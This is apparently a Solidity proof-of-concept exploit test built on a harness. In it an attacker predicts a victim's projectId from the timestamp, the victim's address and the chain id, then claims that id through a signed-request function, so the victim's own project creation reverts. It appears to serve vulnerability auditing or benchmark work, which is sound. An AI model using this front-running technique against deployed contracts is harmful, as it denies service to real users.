// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_190_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim1 = address(0xB0B1);
        address victim2 = address(0xB0B2);
        uint256 attackerPk = 0xA77AC;
        address attacker = vm.addr(attackerPk);

        _victim(victim1);
        _victim(victim2);
        _attacker(attacker);

        // Probe before: victim1 creates a project successfully
        vm.prank(victim1);
        bool okBefore = _probe("createProjectID", address(blueprint), abi.encodeCall(blueprint.createProjectID, ()));
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker consumes victim2's derived projectId via the WithSig path
        bytes32 victim2ProjectId = keccak256(abi.encodePacked(block.timestamp, victim2, block.chainid));
        _attackWithSig(attacker, attackerPk, victim2ProjectId);

        // Probe after: victim2's createProjectID now reverts due to collision
        vm.prank(victim2);
        bool okAfter = _probe("createProjectID", address(blueprint), abi.encodeCall(blueprint.createProjectID, ()));
        assertFalse(okAfter, "after probe should revert");
    }

    function _attackWithSig(address attacker, uint256 pk, bytes32 projectId) private {
        string memory rec = "rec";
        string memory url = "https://example.com";
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(projectId, rec, url, sig);
    }
}
